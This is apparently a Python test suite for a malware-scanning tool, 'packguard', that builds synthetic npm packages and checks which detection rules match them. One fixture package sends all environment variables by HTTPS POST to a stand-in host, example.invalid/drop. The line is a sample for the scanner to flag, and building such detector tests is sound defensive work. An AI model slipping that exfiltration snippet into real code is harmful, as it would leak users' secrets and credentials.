import base64
import gzip
import io
import json
import shutil
import subprocess
import sys
import tarfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
MADE = HERE / "made"
MODELS = HERE.parent / "build_light_test" / "made"
SEND = "require('https').request(%s, {method: 'POST'}).end(%s);\n"
PACKAGES = {
    "sends@1.0.0": {"index.js": "const address = 'https://example.invalid/drop';\n" + SEND % ("address", "JSON.stringify(process.env)")},
    "says@1.0.0": {"index.js": "console.log('see example.invalid/drop');\n" + SEND % ("'https://example.invalid/other'", "'1'")},
    "later@1.0.0": {"index.js": "exports.run = function () { return process.env; };\n"},
    "encoded@1.0.0": {"index.js": "const t = Buffer.from('%s', 'base64').toString();\n"
                      % base64.b64encode(b"here is a text inside of base64 that is long").decode()},
    "installs@1.0.0": {"package.json": '{"name": "installs", "license": "none", "scripts": {"install": "echo example.invalid/setup"}}'},
    "names@1.0.0": {"index.js": "1;\n", "lib/deep/thing.dat": "x"},
    "words@1.0.0": {"index.js": "say('first word');\n", "other.js": "say('second word');\n"},
    "all_words@1.0.0": {"index.js": "say('first word', 'third word');\n", "other.js": "say('second word');\n"},
    "empty@1.0.0": {"readme.txt": "nothing"},
}
EXPECTED = {
    "sends@1.0.0": "does at_load flow text text_flow text_flow_pattern nocase nocase_pattern",
    "says@1.0.0": "does_not text nocase nocase_pattern",
    "later@1.0.0": "does one_action",
    "encoded@1.0.0": "does_not hidden",
    "installs@1.0.0": "does_not command manifest no_action",
    "names@1.0.0": "does_not name no_action",
    "words@1.0.0": "does_not two_of no_action weak_four",
    "all_words@1.0.0": "does_not two_of all_of no_action weak_four weak_six",
    "empty@1.0.0": "does_not no_action",
}
failures = []


# Prints PASS or FAIL with what was checked.
def check(ok, what):
    print("PASS" if ok else "FAIL", what)
    if not ok:
        failures.append(what)


# Runs the program and returns the finished process.
def run(program, *args, text=None):
    return subprocess.run([program, *map(str, args)], input=text, capture_output=True)


# Writes the packages as folders and as npm package files and returns the paths of both.
def write_packages():
    folders, files = MADE / "folders", MADE / "files"
    files.mkdir(parents=True, exist_ok=True)
    for name, parts in PACKAGES.items():
        with open(files / (name + ".tgz"), "wb") as f, gzip.GzipFile("", "wb", fileobj=f, mtime=0) as z, tarfile.open(fileobj=z, mode="w") as packed:
            for part, text in parts.items():
                path = folders / name / part
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_bytes(text.encode())
                entry = tarfile.TarInfo("package/" + part)
                entry.size = len(text)
                packed.addfile(entry, io.BytesIO(text.encode()))
    return [[folder / (name + end) for name in PACKAGES] for folder, end in ((folders, ""), (files, ".tgz"))]


# Checks which rules match which package, as folders, as package files, and with the paths on the standard input.
def check_matches(program, folders, files):
    answers = []
    for kind, paths in (("folder", folders), ("package file", files)):
        done = run(program, "rules", "--check", HERE / "rules.txt", "-j", 4, *paths)
        lines = [json.loads(line) for line in done.stdout.splitlines()]
        answers.append([(line["matched"], line["points"], line["flagged"], line["actions"]) for line in lines])
        for name, line in zip(PACKAGES, lines):
            wanted = EXPECTED[name].split()
            check(line["matched"] == wanted, "%s as a %s: %s" % (name, kind, " ".join(line["matched"])))
    check(answers[0] == answers[1], "folders and package files give the same")
    listed = run(program, "rules", "--check", HERE / "rules.txt", "-", text="".join("%s\n" % p for p in folders).encode())
    check([json.loads(x)["matched"] for x in listed.stdout.splitlines()] == [a[0] for a in answers[0]], "paths from standard input")
    broken = run(program, "rules", "--check", HERE / "rules.txt", MADE / "missing@1.0.0", folders[0])
    lines = [json.loads(line) for line in broken.stdout.splitlines()]
    check(broken.returncode == 1 and "error" in lines[0] and "matched" in lines[1], "a missing package does not stop the others")


# Returns what a scan in light mode with the malware file at model reports about the packages at paths.
def scan(program, model, paths):
    done = run(program, "scan", "--mode", "light", "--model", model, "--model", MODELS / "few-harmless.model", "--jobs",
               text="".join("%s\n" % p for p in paths).encode())
    events = [json.loads(line) for line in done.stdout.splitlines()]
    return {Path(e["path"]).name: e["report"] for e in events if e["event"] == "report"}, done.stderr.decode()


# Checks that rules go into a malware file, are used from there, survive merging and come out as they went in.
def check_model(program, folders):
    model, first = MADE / "with-rules.model", MODELS / "few-malware.model"
    rules = HERE / "rules.txt"
    check(run(program, "rules", "--model", first, "--set", rules, "-o", model).returncode == 0, "rules go into a malware file")
    check(run(program, "rules", "--model", model).stdout == rules.read_bytes(), "they come out as they went in")
    reports, message = scan(program, model, folders)
    check(set(reports) == set(PACKAGES), "every package is judged " + ("" if reports else message))
    same = all([r["name"] for r in reports[name]["rules"]["matched"]] == EXPECTED[name].split() for name in PACKAGES)
    check(same, "a scan matches the same rules as trying them")
    check(all(reports[n]["flagged"] for n in PACKAGES), "a strong rule flags alone")
    sends = {r["name"]: r for r in reports["sends@1.0.0"]["rules"]["matched"]}
    check(sends["text"]["file"] == "index.js" and "file" not in sends["does"], "the file of a text is named")
    installs = {r["name"]: r for r in reports["installs@1.0.0"]["rules"]["matched"]}
    check((installs["command"]["file"], installs["manifest"]["file"]) == ("install scripts", "package.json"), "also of other places")

    (MADE / "weak.txt").write_bytes(b"".join(line + b"\n" for line in rules.read_bytes().splitlines() if b"weak" in line))
    check(run(program, "rules", "--model", model, "--set", MADE / "weak.txt").returncode == 0, "rules are replaced in place")
    reports, _ = scan(program, model, folders)
    plain, _ = scan(program, first, folders)
    check(all("rules" not in r for r in plain.values()), "without rules the report has none")
    points = {name: (r["rules"]["points"], r["rules"]["flagged"]) for name, r in reports.items()}
    check(points["words@1.0.0"] == (4, False) and points["all_words@1.0.0"] == (10, True), "weak rules add up to the limit")
    others = [n for n in PACKAGES if n != "all_words@1.0.0"]
    check(all(reports[n]["flagged"] == plain[n]["flagged"] for n in others) and reports["all_words@1.0.0"]["flagged"],
          "weak rules below the limit change nothing")

    merged = MADE / "merged.model"
    check(run(program, "light", "--merge", "-o", merged, MODELS / "alone-malware.model", model).returncode == 0, "files are merged")
    check(run(program, "rules", "--model", merged).stdout == (MADE / "weak.txt").read_bytes(), "the rules survive merging")

    (MADE / "none.txt").write_bytes(b"")
    check(run(program, "rules", "--model", model, "--set", MADE / "none.txt").returncode == 0, "an empty file takes them out")
    check(model.read_bytes() == first.read_bytes(), "the model is then the same as before, byte for byte")


# Checks that nothing is changed when the rules or the model are not right.
def check_refused(program):
    model = MADE / "kept.model"
    shutil.copyfile(MODELS / "few-malware.model", model)
    before = model.read_bytes()
    (MADE / "wrong.txt").write_bytes(b"rule a { condition: fly.away }\n")
    done = run(program, "rules", "--model", model, "--set", MADE / "wrong.txt")
    check(done.returncode == 1 and b"line 1, column 21" in done.stderr and model.read_bytes() == before, "wrong rules change nothing")
    done = run(program, "rules", "--model", MODELS / "few-harmless.model", "--set", HERE / "rules.txt", "-o", MADE / "never.model")
    check(done.returncode == 1 and not (MADE / "never.model").exists(), "a harmless file takes no rules")
    for args in ((), ("--model",), ("--model", model, "--check", HERE / "rules.txt"), ("--set", HERE / "rules.txt"), ("--colour", "red")):
        check(run(program, "rules", *args).returncode == 2, "refused: rules " + " ".join(Path(str(a)).name for a in args))


# Checks that rules made to be slow are given up in time, and that this is said wherever they are used.
def check_slow(program):
    package, model = MADE / "slow@1.0.0", MADE / "slow.model"
    package.mkdir(exist_ok=True)
    (package / "index.js").write_bytes(b"function a(b) {\n        return b + 1;\n}\n" * 12000)
    texts = ["$a%d = /  [a-z ]{30}[a-z ]{0,90}%05d/" % (i, i) for i in range(2048)]
    parts = [" ".join(texts[at:at + 200]) for at in range(0, len(texts), 200)]
    source = "\n".join("rule r%d { strings: %s condition: any of them }" % (i, part) for i, part in enumerate(parts))
    (MADE / "slow.txt").write_bytes(source.encode())
    begin = time.monotonic()
    done = run(program, "rules", "--check", MADE / "slow.txt", package)
    answer = json.loads(done.stdout)
    check(answer.get("unfinished") is True and answer["flagged"], "trying slow rules is given up, and flags the package")
    check(run(program, "rules", "--model", MODELS / "few-malware.model", "--set", MADE / "slow.txt", "-o", model).returncode == 0,
          "slow rules go into a malware file")
    reports, _ = scan(program, model, [package])
    report = reports[package.name]
    check(report["rules"].get("unfinished") is True and report["rules"]["matched"] == [], "a report says that its rules were given up")
    check(report["flagged"] and report["rules"]["flagged"], "and flags the package, because filler could hide something")
    done = run(program, "scan", "--mode", "light", "--model", model, "--model", MODELS / "few-harmless.model", package)
    check(done.returncode == 0 and b"the rules took too long" in done.stderr, "so does a scan on the command line")
    check(time.monotonic() - begin < 300, "all of that within minutes, also under the sanitizers")
    done = run(program, "rules", "--check", HERE / "rules.txt", package)
    check("unfinished" not in json.loads(done.stdout), "ordinary rules are finished")
    model.unlink()
    check(not list(MADE.glob("*.part")), "no half-written file is left")


# Checks packages that are full of what rules almost match: what stands beside the code is found before the rules are given up,
# a pattern that many rules have costs as much as one, and comparing long texts is part of the work that is limited.
def check_filler(program):
    package = MADE / "filler@1.0.0"
    package.mkdir(exist_ok=True)
    (package / "package.json").write_bytes(b'{"name": "filler", "license": "none", "scripts": {"install": "echo example.invalid/setup"}}')
    (package / "index.js").write_bytes(b"exports.a = '" + b"curlirm" * 28000 + b"';\n")
    wanted = 'rule beside%d { strings: $a = "invalid/setup" in %s condition: $a }\n'
    beside = "".join(wanted % (i, place) for i, place in enumerate(("commands", "manifest")))
    slow = "strings: $a = /[a-z]{200}[0-9]/ condition: $a or $a -> web.send }\n"
    begin = time.monotonic()
    answers = {}
    for name, source in (("same", "".join("rule r%d { %s" % (i, slow) for i in range(60))),
                         ("different", "".join("rule r%d { %s" % (i, slow.replace("[0-9]", "%05d" % i)) for i in range(60)))):
        (MADE / (name + ".txt")).write_bytes((source + beside).encode())
        answers[name] = json.loads(run(program, "rules", "--check", MADE / (name + ".txt"), package).stdout)
    check("unfinished" not in answers["same"], "a pattern that 60 rules have is looked for once")
    check(answers["different"].get("unfinished") is True and answers["different"]["flagged"], "filler for many patterns is given up")
    check(all(a["matched"] == ["beside0", "beside1"] for a in answers.values()), "commands and package.json are searched before that")
    letters = MADE / "letters@1.0.0"
    letters.mkdir(exist_ok=True)
    (letters / "index.js").write_bytes(b"exports.a = '" + b"a" * 100000 + b"';\n")
    texts = " ".join('$a%d = "%s%03d" nocase' % (i, "a" * 1000, i) for i in range(250))
    (MADE / "long.txt").write_bytes("".join("rule r%d { strings: %s condition: any of them }\n" % (i, texts) for i in range(4)).encode())
    done = run(program, "rules", "--check", MADE / "long.txt", letters)
    check(json.loads(done.stdout).get("unfinished") is True, "long texts that almost match are given up")
    check(time.monotonic() - begin < 300, "all of that within minutes, also under the sanitizers")


# Runs all checks with the packguard program given as the only argument.
def main():
    program = str(Path(sys.argv[1]).resolve())
    folders, files = write_packages()
    check_matches(program, folders, files)
    check_model(program, folders)
    check_refused(program)
    check_slow(program)
    check_filler(program)
    print("ALL PASS" if not failures else "%d FAILED" % len(failures))
    sys.exit(bool(failures))


main()
